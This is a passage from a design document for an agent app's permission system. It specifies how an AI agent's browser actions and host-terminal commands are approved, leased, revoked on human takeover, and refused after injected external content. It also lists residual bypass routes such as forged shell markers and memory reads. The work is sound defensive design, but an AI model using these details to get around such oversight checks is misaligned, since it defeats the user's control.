The host stores one choice per conversation session only in memory, shared by browser and host terminal, and clears it at session teardown. There is no child inheritance (see the [owner decision 2026-11-02](permission-decision-tree.md)). Global execution mode, generic remembered grants and exact shell allows cannot bypass this surface decision. Headless actions on either surface always deny, regardless of choice, global mode or an allow rule.

Admission checks and deny rules remain authoritative. An explicit ask rule precedes the session choice and requires a normal card, including when the saved choice is Allow or Auto. Genuine other-principal/taint and other forced floors bypass the selector and retain one-shot approval. An upload signal on either user-owned surface always asks the human with a normal card, even under Allow all or Auto. It skips the logical reviewer, and headless denies. These surfaces have no sandbox egress boundary; session choices and logical-only Auto still govern other actions. Credential entry, payments and irreversible submission protections remain enforced for every choice. Selection comes only from the authenticated native owner's valid live answer, never tool arguments. Physical terminal typing is a user action outside this pipeline.

The host resolves the actual session actor and direct parent from trusted tool
context. Window discovery does not authorize another conversation's owned tab.
Owned-tab access allows the owner, the owner's direct parent, or a caller whose
direct parent is that owner. The relation spans one parent/child step in either
direction, never a grandchild, sibling, or unrelated session. A current lease
still belongs exclusively to its exact actor.
Agent mutation needs a valid scoped control lease and live `agent-active` mode.
Recognized human input or Stop persistently pauses mutation until explicit trusted-chrome
Resume. Page observation may continue under its ordinary policy. Resume changes
the control generation; an earlier approval must fail even if tab and origin
look unchanged. Effects recheck window, actor, lease, origin, document, target
reference, and control generation across asynchronous boundaries.

Mouse attribution is bounded dispatch/receipt correlation because native mouse
receipts expose no injected-versus-human bit. The host arms exact guest,
button, coordinates, click count, down/up phase, and order once per receipt;
unmatched or expired input revokes the sequence and pauses mutation. A matching
human click during the armed interval cannot be distinguished. This is not an
absolute human-input provenance guarantee. Marked wheel events authorize only
their expected derived scroll sequence; keyboard debugger-source checks remain.
Stop provides an explicit takeover path independent of mouse correlation.

Ordinary pointer/range drag requires observed native down and up. HTML5 text
drag does not substitute a generic release acknowledgement for a missing raw
receipt: it requires a browser-originated `dragIntercepted` event correlated to
the observed source press, exact current guest/document/lease, and validated
source/target references. Only the captured immutable bounded text payload is
used for enter/over/drop. Interception grants no file-upload authority.

The internal protocol surface is a fixed `Input.setInterceptDrags`,
`Input.cancelDragging`, and `Input.dispatchDragEvent` path, not a model-facing
dispatcher. Accepted browser payloads are limited to at most 16 items and 64 KiB
of UTF-8 text and metadata, using `text/plain`, `text/html`, or `text/uri-list`
items; files, file URLs, and absolute-host-path payloads are refused. Optional
metadata and operation masks are validated rather than copied as authority.
Source cancellation and confirmed interception disable precede destination
enter/over/drop. A failed pre-drop teardown sends no drop and detaches/quarantines
an uncertain debugger session. Cancellation after destination entry sends a
bounded cancellation to the original session; it never retargets another guest.
Once a drop is dispatched, a lost acknowledgement means its effect is unknown:
the error must warn against automatic repetition. Cleanup cannot make that
uncertainty a retry-safe failure or a proven success.

Agent-origin actions on independent native pages use page-local focus emulation
whether visible or parked; they never borrow native keyboard focus. Parked
independent pages require no renderer focus receipt or restoration. Page-local
focus requires an exact main-document node; a null native focused frame is
accepted only under that proof, and a different frame fails. User entry into a
presented independent page records takeover before native focus and refuses
parked pages or hidden owning windows. Actual user focus also invalidates agent
control; agent-marked actions do not become user takeover. User navigation,
back, forward and reload invalidate control before navigating.

The retained user-page webview host keeps its existing focus rules. For visible
keyboard effects, host-owned focus resolves the same active embedded tab
through its stored renderer ID and preserves the exact guest, document,
generation, and lease across awaits. Trusted renderer focus is only a request;
native guest focus and `focusedFrame === mainFrame` must be observed. Parked
webviews do not receive real keyboard events. Before hiding a visible webview,
the renderer waits for main to block keyboard delivery and return native focus;
showing precedes clearing parking. Native select changes use a fixed isolated
function on the exact enabled main-document control, with final option/value
and accessibility checks. Popups retain native selection and focus checks. All
guest, document, generation and lease guards remain authoritative. The
[browser lifetime contract](architecture.md#browser-control-and-tab-lifetime)
owns host selection, retention and presentation.

Acquiring a lease keeps the already-approved control generation stable. A
page-input action can finish through navigation only after a confirmed final
input effect and a typed document transition; no following input reaches the
replacement document. A navigation request may follow document transitions only
while its original caller, tab, and lease remain valid. Generic aborts,
takeover, caller cancellation, lease loss, or destruction remain failures rather
than page-load success.

Typed hover, drag, native selection, targeted scroll, and upload retain the
same document/frame/recipient and sensitive-field guards as existing actions.
Unsupported or ambiguous controls fail explicitly. Native child-window discovery
does not grant the popup its opener's approval. Popups require their own current
origin approval and retain child-window isolation and owner-window checks.
Embedded stop/pause/Resume APIs accept renderer slot IDs; popup pause/Resume
APIs accept main-issued popup handles. The host validates kind and owning
window, with no alias between those target namespaces.

`browser.upload({tabId?, ref})` has no model- or renderer-supplied host path.
It always requires explicit allow-once, including on an agent-created tab, then
a trusted native file picker naming the destination. Composer attachment
approval does not grant a browser upload. Cancellation consumes or revokes that
upload lease and sends no files.

The host binds an upload lease to window, session, tab, origin, document,
element reference, and control generation. It validates file type, regular-file
identity, sensitive-path policy, count, and size; stages bounded private readonly
byte copies; and rechecks the destination after every await. Pathname checks
alone do not prove immutable bytes. Staging outlives the tool result and stays bound to the
selected input/document. Replacement, navigation, guest destruction, and shutdown
release that selection. Native validation must separately verify browser read
behavior across those boundaries; tool completion alone is not a release trigger.
A process-wide storage ceiling includes active staging. Cleanup removes only
the current process's verified owned staging. Unknown crash leftovers are
neither adopted nor automatically deleted. Tool output contains nonsecret names,
counts, sizes, and status, never host paths or a reusable upload capability.

Bookmarks, history, find, zoom, previews, download status, and site decisions
are trusted browser-chrome operations, not new agent data-export authority.
Camera, microphone, geolocation, and notification checks require the live
requesting origin, owned guest, and verified current main frame; iframe origins
and redirects do not inherit unrelated grants. Fullscreen capability remains
`false` until safe exit UI exists; a stored allow cannot override this capability
gate. Unknown permissions deny. Download Save consent and rate limits remain
in force.

## Commands Typed Into A Workspace Terminal

Each visible workspace or side-work-panel terminal has one native host shell.
A side-work-panel mount is labeled **My terminal (host) · No agent access**; a
workspace mount is labeled **My terminal (host) · Agent commands need your
approval** (see [Host command control](#host-command-control)). It uses real HOME,
the configured native interpreter/profile and a validated initial directory. zsh
and bash use a per-PTY temporary rc directory and nonce-authenticated hooks,
sourcing the actual startup files before hooks and restoring the original ZDOTDIR
for user startup files. pwsh launches with `-NoProfile -NoExit -Command` and inline
startup that dot-sources the user's profiles in PowerShell's own order before the
hooks. Only user profiles obey script execution policy; no owned script file is sourced.
On Windows the nonce directory is a fresh child of the private Ave
home, created owner-only and inheritance-protected by the home's own protection
helper and verified on read-back before the nonce is written; a temporary
directory would inherit its parent's DACL. If the home is not private, pwsh
starts natively without integration. This never runs the disposable-HOME installer against real HOME. Unsupported
interpreters or integration failure preserve the normal user shell and report why
integration is unavailable; unverified current directory/exit state stays unknown.
Integration is not authority to type, read host output or claim native support.

The first owned startup step (zsh's temporary `.zshenv`, bash's rcfile, pwsh's inline startup) reads
the nonce into an unexported shell variable and deletes its file before any user
startup file runs, so a user rc or a loader it starts cannot read the file and
forge markers. Residual limit: user startup files run in the same shell and can
still read that variable, and system startup files read before the wrapper
(such as `/etc/zshenv`) run before the nonce exists. Same-user processes are not
an isolation boundary.

A system zshrc that runs `compinit` (Ubuntu's `/etc/zsh/zshrc` does) runs while
ZDOTDIR is the temporary directory, so its completion dump is written there and
rebuilt for every host terminal, which slows startup; the user's own
`.zcompdump` is neither read nor changed. Pointing the dump at the real HOME
would write there, so it is accepted as a startup-cost limit; the dump is
removed with the temporary directory when the terminal closes. A user who
calls `compinit` from their own `.zshrc` runs it with their real ZDOTDIR
restored.

For a bash login launch, the wrapper explicitly sources the system profile and
first readable user login profile before hooks using an interactive rc launch.
The shell's read-only `login_shell` flag remains false, and automatic logout-file
semantics are not emulated. This startup compatibility limit does not grant
agent access.

Tools, ambient context, observation snapshots and continuations cannot read host
startup, user commands or scrollback. The one agent path into a host shell is
[Host command control](#host-command-control): one surface-authorized command
from the terminal's own workspace pane chat, whose own output span returns to
that chat. Only an explicit user block-attachment action may share other host
content, as user-provided untrusted context. Side-work-panel host terminals have
no agent read/write authority. Focus alone never creates it. The [workspace guide](../guides/browser-terminal-workspace.md#terminal-lanes)
explains the visible host and inline isolated surfaces.

An ordinary conversation executes commands through `bash` or `powershell`.
Each invocation gets a fresh execution plan and a block showing the route,
working directory, status and output. POSIX contained Bash calls can run in
the background as blocks with their own container. The shell policy also
supports an approved host route. The workspace terminal is a separate
user-owned surface.

`terminal_run` ([terminal-run.ts](../../src/tools/terminal-run.ts)) requires
the exact requesting chat's bound workspace terminal. It applies the
[host command controls below](#host-command-control) and refuses a call
without a bound terminal with guidance to use the shell tools. A `terminal_read` call
consumes the exact continuation returned by `terminal_run` and can disclose
only the corresponding command span in the same authorized user turn.

Host integration marks prompts, working directories and exits for zsh, bash
and pwsh. Agent commands require an authenticated empty prompt and either
bracketed paste or a verified Windows PSReadLine editor.

### Host command control

A workspace pane chat bound to a host terminal (the pane binding, for that exact
conversation, never a parent or an active tab) may ask `terminal_run` to type
one command at a time under its [user-owned surface choice](#user-owned-surface-choices). Main owns the boundary
([host-terminal-control.ts](../../src/main/terminal/host-terminal-control.ts),
[terminal-run.ts](../../src/tools/terminal-run.ts)):

- **User turn.** Only the model query of a turn the user typed at the keyboard
  in that pane chat carries the host-terminal turn capability
  ([host-terminal-turn.ts](../../src/tools/host-terminal-turn.ts)): no remote
  controller other than the owner's paired computer, unattended authority, agent message, attachment or staged
  guidance behind it, and never a sub-agent (which runs with the capability
  masked). "Typed at the keyboard" is never read from the origin string:
  every turn defaults to a non-user origin, and main makes a turn the user's
  only by minting a single-use `VerifiedUserKeyboardIntent`
  ([chat-origin.ts](../../src/shared/chat-origin.ts)) from a send whose
  gesture token preload consumed, which `runTurn` spends; a `user-keyboard`
  origin without it fails the turn. Main sees preload's consumed-token
  report (`userActivation: true`), not the token. Chat send, guide,
  side-chat and pane-chat send, edit-resend, continue and retry each carry
  their click's token; a queued auto-send stays `queue-auto`. A
  checkpoint branch consumes its click's token as the request leaves; main
  holds the minted intent as a single-use grant bound to that branch's
  source and target sessions and to the loop's session epoch at the fork,
  so a slow fork or load cannot outlive the click. The loop moves that epoch
  on every change of its session identity, so the grant holds only while
  the one change since the fork is the load of the target. Any other swap
  (a new chat, closing the tile, another session, leaving and returning)
  moves the epoch past it. The auto-continue spends the grant. A second use,
  another session or a newer branch refuses it, and an unredeemed grant
  lapses ten minutes after the fork. A loop's `sessionId` and
  `sessionEpoch` are getters; `replaceSessionIdentity` is their only writer
  and moves both together, for a main loop and a sub-agent child alike.
  The compiler rejects any other assignment, and a test keeps the backing
  fields private to that method.
  The headless `ave exec` prompt is the owner's via its unattended
  authority and never gets the capability. The inventory of entry points and
  their classification is a test over the compiler's syntax tree
  ([turn-entry-classification.test.ts](../../src/engine/turn/__tests__/turn-entry-classification.test.ts)).
  It follows aliases and counts computed calls.
  A routine, plugin or app message, or any other turn, is refused
  before a card. The turn id is sealed into the approval; the authorization
  step also requires that same turn, still speaking for the user. Both turn
  facts below are irreversible and are set by the conversation history's one
  write (`ConversationHistory.commit`), for each row it has not held before,
  so no producer can skip them. A user row appended mid-turn that the user
  did not type in the composer (staged app or plugin guidance, an agent
  message, a sub-agent's report, stop-hook feedback, or any future producer
  that does not declare keyboard provenance) records that another principal
  spoke: from then on every host command in the turn is refused with no card,
  even when a later file read changes the tool trust origin. A tool result
  (a file, a page, a plugin's, a browser's or a sub-agent's text, a command's
  output, an invalid-argument error, a refusal, or a tool search or plugin
  request), or any new row a host transform brings in (a compaction summary,
  wire or disk input restored mid-turn), records external content. A held row
  id proves nothing: a row under it is compared, by a digest of its role,
  content, tool structure and provenance, with what was committed, and a
  changed row counts as new content unless its transform declared itself and
  the row is exactly that transform's output: a stale tool-result truncation
  must equal the one host rewrite (`staleToolResultRewrite`, which eviction and
  mark-stale both use) applied to the committed row, and a metadata-only change
  must leave the content digest unchanged. In-place metadata changes go through
  the history's `updateRowMeta`. Composer guidance counts as the user's own words
  only when it carries the same one-shot keyboard intent a send consumes; a
  queue flush or any call without that intent is another principal's. A
  missing, forged, consumed or expired intent token is never rescued by the
  browser's lingering user activation, for a guide or a send. Host-computed
  principal and taint facts retain the forced-floor behavior in the
  [decision tree](permission-decision-tree.md); a session surface choice does
  not clear them. The final PTY write, disclosed output span and terminal_read
  continuation remain bound to the exact current turn. Turn end ends the lease.
- **Target.** Two records must both say workspace: the mount's declared purpose
  (every spawn and replay declares `workspace` or `side-panel`) and main's own
  layout record of the window, where the tab sits in a workspace pane rather than
  the side panel ([browser-tab-registry.ts](../../src/main/browser/browser-tab-registry.ts)
  `surfacePlacement`). A renderer purpose that contradicts the layout record
  grants nothing, and a placement change in that record is a binding change. The
  shell must have authenticated integration. A shell with no
  prompt marker yet (for example while `compinit` runs) refuses with that reason.
  Typing needs a fresh attested empty prompt, the exact incarnation, the pane
  binding and the control lease below.
- **Windows editor.** PowerShell 7 can offer the [PSReadLine editor](../../src/main/terminal/pwsh-editor.ts)
  when Enter uses AcceptLine and F12 is free. The shell must own its console
  alone and report a filesystem location equal to its process directory.
  The host checks console membership independently before each effect. Only
  the wake key goes into the PTY. A one-use named pipe connects the editor
  to the app process. The editor checks the server PID and proves its fresh
  prompt ticket. The host checks the exact inserted line before returning
  a commit. The editor rechecks the line, directory and console immediately
  before AcceptLine and withdraws an uncommitted insertion on failure.
  PowerShell rules apply. The [literal cmdlet list](../../src/shared/terminal-command-text.ts)
  excludes aliases, providers, compound commands, programs and scripts.
  Other PowerShell prompts retain direct user input only.
- **Decision.** The host terminal uses the shared [per-session surface choice](#user-owned-surface-choices), together with the browser choice. The command
  and physical cwd remain host-computed policy subjects. Existing deny rules,
  admission, true other-principal/taint floors and ordinary exfiltration guardrails still apply.
  The session choice replaces the intrinsic per-command human/exact-rule
  requirement; remembered generic or exact shell grants do not bypass it. The retired `HostTerminal(...)` rule grammar is not accepted or saved. Existing stored entries remain visible in Permissions as no longer used, with a delete action; they grant no authority.
  Auto uses the dedicated logical-consistency review, not general shell risk
  heuristics. Headless denies. A native card names the recipient terminal,
  shell, command and physical directory; its valid answer never authorizes a
  different recipient or turn.
- **Execution recheck.** Before typing, main rechecks the session, turn, binding,
  placement, incarnation, shell, control generation, the shell's reported
  directory and its device/inode. Any change refuses. The invocation runner
  seals the host shell execution route the permission decision saw (route
  `host`, its path-policy relaxations); a host that would now route shell
  effects elsewhere is refused before the card.
- **Final effect check.** At each check before an agent write (the reset, the
  paste, Enter), the typing protocol rebuilds the execution route and then,
  after that await and with nothing asynchronous before the write, re-proves
  the sealed directory identity (reported directory, realpath, device and
  inode): a relaxation or route that differs from the decision fails with the
  path-policy mismatch error. Either refusal writes nothing further; after the
  paste it clears the line with one Ctrl-C while the lease holds.
- **Control lease.** Admission takes one generation-bound agent lease. Every
  agent byte passes the lease check at the final PTY write. Any user input
  (except an exact emulator reply), **Take over**, **Stop**, a purpose or
  placement change, a changed binding, the turn's end or the shell's exit
  revokes it synchronously, before the user's bytes reach the shell. User input,
  Take over, Stop, a purpose or binding change move the control generation even
  with no lease, so a card still pending for that terminal types nothing once
  approved. Stop sends one Ctrl-C only for the lease's own block: at once while
  it runs, or, when Enter was pressed but the shell has not started it yet, once
  when it starts. That deferred interrupt is bound to the Stop's control
  generation, the incarnation and the lease's turn: user input, a new prompt,
  any later control change (placement, binding, take-over), the turn's end or
  10 seconds without a start drop it. A turn stopped after the paste but before Enter clears the line with
  one Ctrl-C while the lease holds. After a take-over the agent cannot type again
  until the user presses **Hand back** at an empty, quiet attested prompt; vi
  mode, a right-hand prompt or a not-found handler do not block it. A refusal
  names the prompt's state (unsent input, a running command, waiting for a
  prompt, no integration, exited). Hand back resumes nothing, and a side panel
  mount shows no hand-back strip.
- **Disclosure.** Output is attributed at PTY receipt: only bytes that arrive
  while the lease holds enter that command's span, at most 96K characters (the
  newest kept), and a revocation drops the undelivered parser tail. The exit code
  is returned only when the authenticated exit marker arrived under the lease.
  The span returns only to the requesting conversation in the user turn that ran
  it (`terminal_read` continuations by block id); at most 8 spans are kept per
  incarnation. If the
  shell runs a different command or directory than approved, disclosure stops,
  the mismatch is audited and the terminal is taken over. Bytes already written
  to the operating system cannot be retracted.

The interaction comparison is [Warp's take-over controls and
optional auto-approval](https://docs.warp.dev/agents/capabilities/agent-profiles-permissions/).
The useful comparison is visible control transfer. Ave's host path requires
exact command admission and bounded output disclosure; it does not adopt
auto-approval or full terminal-buffer sharing.

### Agent-changed file review

Host terminals, including the agent-inaccessible side-work-panel terminal, show
an advisory inline warning when a command uses a file with concrete successful
agent-write evidence from this application session. Direct scripts and sourced
files, target recipes in makefiles, package scripts and their referenced scripts,
and physical local-bin entry points (only where a package runner puts them on
PATH) are matched conservatively. A runner matches only in a proven executing
form: every option before the operand is on a short per-runner list, and an
option that takes a value has one the list validates (a shell's `-o errexit`,
`make -j N` with a positive count, `-s`, `-C dir`, `-f file`, `--silent`
before a package runner's subcommand, `npx --no-install`). A package runner
given `--version`, `-v`, `--help` or `-h` anywhere in its arguments runs no
script, and a command word is looked up only among the listed runners, never
among object properties. Any other option or value, including dry runs,
version or help output, syntax checks, preloads and variable assignments, is
uncertain and never a positive match: precision wins over recall. The command
continues without a confirmation dialog. Only a positive match to at least one
agent-changed file warns: commands with no file reference, shell-integration and
prompt internals, and unresolved dynamic indirection never do. The warning is
an inline annotation on the matched command's own row, drawn as a renderer-only
terminal decoration after the command text like a trailing shell comment. Main
names each authenticated command block on the C marker it regenerates for the
view, together with a per-terminal view token it hands only to the renderer and
never to the shell; the renderer anchors nothing without that token, so program
output cannot forge an anchor in any OSC encoding. Nothing is written to the
shell, the PTY or the terminal buffer, so no rows are taken and the annotation
scrolls with its block until its row leaves the scrollback. The annotation
starts after the command text, measured in cells, and never covers it: on a
long command row it shrinks to the warning and its button, then to the warning
glyph alone, and a row the command fills gets none (the badge still counts the
file). Only the latest command that matched offers [view changes]; earlier
matches remain as dim history text, and later commands that matched nothing
leave the button where it is. The changes view carries one static note that
detection is best-effort; subprocess writes without concrete path evidence and
dynamic indirection are not claimed covered. Provenance is advisory and is
never permission or terminal authority.

The agent-changed badge appears once, in the terminal's header or tab, and
counts the agent-changed files this terminal's commands used. The badge and
[view changes] open the terminal's 변경 파일 (changed files) view with the clicked
file selected; no panel is drawn inside the terminal's output. In a workspace
pane the view is a tab of the pane's work panel, next to the pane's chat: the
same docked column, card and push-aside layout as a conversation pane's work
panel. A side-work-panel terminal shows it in place of the shell, with a way
back; the PTY outlives the switch. The view reuses the conversation's change
UI (the file tree's rows, `TurnChangeDetail` and `FileEditDiff`) in a
matched-only mode: it lists exactly the files main delivered, with no filter,
no folder browsing and no workspace listing call, so it cannot reach a path the
terminal never executed. Each file's text is bounded at 1 MiB and a snapshot's
review text at 4 MiB in all; files past that are listed without a diff. Main sends
each file's change as a turn-review entry built against the recorded
baseline, and a file without one shows that its diff is unavailable: this view
never falls back to reading the file. There is no review or acknowledgement state:
the change has already happened, so the count follows the set of changed files
and never drops on a user action. Canonical physical paths retain session
attribution across symlink aliases and delete/restore. Each attributed write
records the identity (device, inode, birth time) that fstat gives on the
writer's own descriptor: the atomic text write's temporary file (whose inode the
rename moves), the source descriptor `move_file` holds across its rename, or the
descriptor an owned transfer created the file with. The path is never re-opened
to identify it, so a swap between the write and its recording cannot enter the
ledger. A write with no descriptor to report (a no-clobber copy, a document
app's save, any other mutation) records no identity and shows no diff. The diff
reads only through a non-following open whose descriptor has the recorded
identity; it never relies on repeated path checks, so a parent swapped for a
link at any point, or a save that replaced the inode, shows no diff until the
agent writes the path again. The baseline (the text before the write) is
captured only when the read provably came from the file the path names in its
physical parent: a non-following open whose descriptor's identity equals
`lstat` of the path before and after the read, with the parent's identity and
realpath unchanged across it; otherwise no baseline is stored and the change
has no diff. A parent swapped and swapped back entirely between two of those
checks is not detectable without `openat`. That residual is accepted because
review text is display-only: it leaves main only through the terminal's
fileReviews IPC to the renderer views that draw it, and no tool result, model
context, observation feed or `terminal_read` path reads it (a static test pins
this, and the view's reference controls are disabled). At worst the user sees,
in their own app, text of a file they can already read. Deleting a file does not
erase its historical evidence. Evidence lives only in memory for the running
application; restarting clears it. Command use is inferred from command blocks and static
file contents, rather than proof of operating-system file opens.

### Host shell readiness and command checks

The host verifies the shell-reported working directory before policy uses it.
[The foreground check](../../src/main/terminal/shell-process.ts) confirms that
the PTY's foreground process is the original shell, then checks its physical
directory. On macOS it reads the process table and checks the terminal device
for other holders before Enter. On Linux it reads the shell and foreground
group through `/proc` and refuses a shell with children or another process
sharing its terminal. If verification is unavailable, the tool refuses to type.

The command is typed only at an empty prompt, as the shell's own command
markers report it ([terminal-blocks.ts](../../src/main/terminal/terminal-blocks.ts)
`promptState`). Refused with the reason, before the card and again at
execution:

- a running command or full-screen program;
- the user's unsent typing at the prompt, or any keystroke in the last 1.5
  seconds;
- a shell between prompts, or a zsh or bash still drawing its first prompt
  (the model is told to retry in a moment);
- an exited shell or a shell that emits no markers;
- a shell that does not mark the end of its prompt (fish), which is not
  supported;
- a line editor that does not take bracketed paste as plain text, or one with
  vi key bindings. Each prompt reports both (`Keys=`, `Paste=` in its `P`
  marker). zsh reports paste only while `zle_bracketed_paste` is set and the
  `bracketed-paste` and `self-insert` widgets are still the builtins (so
  `bracketed-paste-magic` and `url-quote-magic` count as no paste), and
  reports none while a right-hand prompt (`RPROMPT`) is set: zle draws it
  after the end of the prompt, where it would read as the user's typing at
  every prompt. A shell that reported no paste is refused for that before
  the typing checks below. bash
  reports it while readline has `enable-bracketed-paste on`, which the
  startup file turns on for bash 4.4 and later. Bash before 4.4, such as
  macOS `/bin/bash` 3.2, has none.
- a shell with a command-not-found handler (`command_not_found_handle` in
  bash, `command_not_found_handler` in zsh), reported as `NotFound=` in the
  `P` marker; a shell that does not report it counts as having one
  (`not-found-handler`). The shell runs the handler for any word that is not
  a command, so a line the rules read as running nothing would run the
  handler's code. Ubuntu's `/etc/bash.bashrc` defines one for every
  interactive bash when the `command-not-found` package is installed (it runs
  `/usr/lib/command-not-found`). Ave neither removes nor wraps the handler:
  the user's own typing keeps it, and the refusal tells the model to ask the
  user to run `unset -f command_not_found_handle` (bash) or
  `unfunction command_not_found_handler` (zsh) in that terminal, which
  removes it for that shell only. Wrapping it for typed lines alone was
  rejected: the shell cannot tell a pasted line from the user's own.

Executable shell registries (functions, aliases, command hashes and widgets)
cannot be assigned or appended to by an agent line, including indirect writes
and declaration or registration builtins. A handler cannot be installed earlier
on the same approved line after a prompt reported no handler.

Typing is a fixed protocol (pty-manager `typeLineAtPrompt`):
1. Check the prompt state.
2. Check the shell and its directory with the operating system.
3. Write Ctrl-C. The host terminal turns it into SIGINT, which clears the line editor
   whatever its state: an ESC or Ctrl-X prefix waiting for its next key, a
   half-typed line.
4. Wait for the fresh prompt, then check the directory and the state again.
   bash 5.2 clears the line at once but draws the fresh prompt only when the
   interrupt breaks its wait for a key, so a Ctrl-C that arrives while the
   prompt is still being drawn leaves no fresh prompt until the next key.
   Ctrl-C is sent again every half second until a fresh prompt is drawn
   (3 seconds in all), and after more than one, typing waits until no further
   prompt arrives for a full 500 ms inside that same 3-second budget. Each
   resend checks unchanged user-input generation, foreground shell identity,
   absence of shell children, and the approved directory with the OS. A user
   keystroke aborts immediately, even if the shell redraws its prompt. The OS
   check runs again immediately before pasting. Query the shell's actual
   editable buffer through the integration-owned Ctrl-X Ctrl-V binding and
   require an authenticated empty-buffer acknowledgement for this prompt.
   The prompt must attest the owned binding and original handler; otherwise
   refuse without sending the query. Bash also verifies the active standard
   emacs keymap and reinstalls this reserved key before attesting it, because
   its command-binding registry can retain an entry after a keymap file
   replaces the actual key. A replaced handler or same-name alias is refused.
5. Paste the line between bracketed-paste markers, without Enter.
6. Wait until the line editor's echo of its edit line (wrapping removed) is
   exactly the approved line, then query the actual editable buffer again.
   Enter requires a fresh authenticated acknowledgement containing exactly
   the approved line, unchanged prompt and user-input generation, and another
   OS check. A query widget can repaint the display without changing the
   buffer: the exact echo is checked before querying, and the fresh actual
   buffer acknowledgement supplies the final content check. Its generation
   and content must remain unchanged through the final OS check.
   The private acknowledgement is removed from display and
   scrollback. Otherwise clear the line with Ctrl-C only while the same
   untouched shell remains safe, and refuse (`edit-line-mismatch`).

Inside a paste, the line editor inserts the text and does not read it as
keys. Raw typing after a pending ESC ran `[200~echo hi there~` in place of
`echo hi there` in a real zsh.

Once the shell reports starting the command (its `C` marker, waited for up
to 3 seconds whatever `waitSeconds` is), the line it recorded is compared with
the approved text, even while the command is still running. A difference fails
the call. No `C` marker means the call fails as not verified. It also
writes an audit row with the session, the terminal and the SHA-256 of both
texts. Known false-difference sources, both history options that neither
the terminal's startup file nor the macOS system files set, and that a typed
command cannot set (options are shell state):
- bash records the line through `history 1`. Under `HISTCONTROL=ignorespace`
  (or `ignoreboth`), a line typed with a leading space is not saved, and the
  record shows the previous line.
- zsh hands its hook the line as history will save it. Under
  `HIST_REDUCE_BLANKS`, `echo   a` is recorded as `echo a`.

Both fail closed: the call reports a failure for a command that ran as
approved.

The markers that the hooks print (`D`, `P`, `A`, `C`) carry a per-terminal
nonce, so printed text cannot forge them. The nonce reaches the shell in an
owner-only file in the terminal's temporary startup directory. The startup file reads it into
an unexported shell variable and deletes the file before the first prompt.
The nonce is never in the environment, which other processes can read. Only
the hook functions read it, and they print only to the terminal. bash 4.4 and
later print `C` from `PS0`, which bash writes before running the line,
outside any redirection the line makes. A DEBUG trap would run inside a
group's redirection, so `{ cmd; } > f` would capture the marker.

`B` marks the end of the prompt text, so it comes from the prompt string
itself: the line editor redraws the prompt on a resize or Ctrl-L without
running a hook. Prompt expansion can print anything in the prompt string
(`print -P "$PS1"`, `${PS1@P}`), so `B` never carries the nonce. It carries a
token the hook draws fresh from `/dev/urandom` for each prompt and announces
in that prompt's nonce-carrying `P`. The tracker accepts a `B` only with the
current token, and only while that prompt is up:
- The first `B` ends the prompt.
- A repeated `B` is a redraw: the echo starts over, and the prompt count and
  any typing stay.
- A `B` printed while a command runs is ordinary output.

A command can therefore print only its own prompt's token, during its run,
when it is refused, or a stale one afterwards.

Residual risk: a process that is still running while the next prompt is up
and can read the shell's current state. That means a background job asking
the shell itself (not a copy made when it forked), or reading the shell's
memory, such as `/proc/<pid>/mem` under a permissive `ptrace_scope`. The
validator refuses every way for a command to expand or list shell state (see
below). Nothing else runs at a prompt except the hooks.

The 1.5-second quiet window is a heuristic. A key written to the PTY shows in
the echo only after the shell reads it, so an empty echo just after typing
proves nothing; the window covers that gap. A key the user presses after the
final check, while the approved line is being written, can still mix with
it. Replies the terminal emulator sends by itself on the same channel (focus
in/out, device-attribute, status and cursor-position reports, OSC/DCS
answers) do not count as typing. A cursor-position report and Shift+F3 have
the same shape, so that key does not count either.

The text must be one line that every supported shell runs exactly as shown and
as the rules read it
([terminal-command-text.ts](../../src/shared/terminal-command-text.ts)). Refused
before any card, with no mode that lets them through:

- control characters (newline, tab, ESC and bracketed-paste markers included);
- characters a reader cannot see: format and default-ignorable characters,
  non-ASCII spaces, the braille blank, combining marks on ASCII, and
  whitespace runs longer than 16;
- history expansion (`!word` outside single quotes and `$'…'`, unescaped; a
  leading `^`; the `r` and `fc` re-run commands). Inside double quotes both
  shells expand it, so it stays refused there;
- constructs zsh and bash read differently:
  - an unquoted `#` comment. A `#` inside a `${…}` expansion (`${#x}`,
    `${x#p}`) is an operator, not a comment. The terminal's zsh also runs
    with `interactivecomments`;
  - a word starting with `=`, which zsh replaces with a program's path, as an
    argument, a redirect target or a loop value;
  - zsh parameter flags: `$=x`, `$+x`, `$~x`, `$^x` and their `${…}` forms;
  - the precommand modifiers `nocorrect`, `noglob` and `-`;
  - `repeat` and `foreach`;
  - an assignment word after `command` or `builtin`;
  - the clobbering redirect `>!`;
  - a command made only of redirections, where zsh runs `$NULLCMD` or
    `$READNULLCMD`.

  A differential test found these
  ([terminal-command-differential.test.ts](../../src/main/terminal/__tests__/terminal-command-differential.test.ts)).
  It takes every command of a corpus that the validator accepts and the
  classifier sees in full: the existing cases and their mutations, about
  3,000 commands. Each one runs in a real interactive zsh and bash with the
  terminal's startup file, xtrace on, and a PATH of recording shims. The test
  fails on any program or builtin that ran without the classifier having
  evaluated it with those words. That includes commands the classifier
  marks as hiding code. The terminal's shell reads only its integration
  startup file and the system's, never the user's own, so aliases, functions
  and options from the user's startup files do not apply. Aliases and options
  the user sets by hand in that terminal (such as `setopt extendedglob`) are
  theirs, and this check does not cover them;
- anything that would change the shell for the user's later commands:
  - function definitions;
  - assignments to prompt and hook variables, `PATH`, `IFS`, `TMOUT` and
    similar, written as `NAME=value` or made through `read`, `mapfile`,
    `readarray`, `getopts` or `printf -v` (a variable name taken from a
    variable counts as one of them);
  - builtins that install aliases, traps, hooks, options, key bindings,
    limits, a umask, terminal settings or scheduled commands, edit the
    history, or source code;
  - callback text passed to `mapfile`/`readarray -C`, completion or style
    callbacks, and other builtins that evaluate strings outside the parsed
    command. Formatted printing cannot assign through `%n` or evaluate
    nonliteral numeric operands; variable-name operands cannot hide arithmetic
    or command substitutions in subscripts;
- references to the shell integration's `__ave_*` names; block records also
  redact the marker nonce, so printed text cannot forge markers;
- anything that prints the shell's own state:
  - prompt expansion (`print -P`, `echo -P`, `${…@P}`);
  - any reference to the prompt, hook or line-editor variables (`PS0`–`PS9`,
    `PROMPT*`, `RPROMPT*`, `PROMPT_COMMAND`, `*_functions`, `zle_*`,
    `widgets`), so `echo $PS1` and `printf '%s' "$PS1"` are treated alike;
  - bash's `${…@A}`/`${…@K}` declaration dumps;
  - variable listings: `export`, `readonly`, `integer` or `float` with nothing
    to declare or with `-p`, and `compgen`. `set`, `typeset`, `declare` and
    `local` are refused already;
  - `vared`;
  - `print -z` (the line editor's buffer stack) and `print -s`/`-S` (the
    history). `history` itself is refused as shell state;
- a construct the shell analysis does not model (`case`,
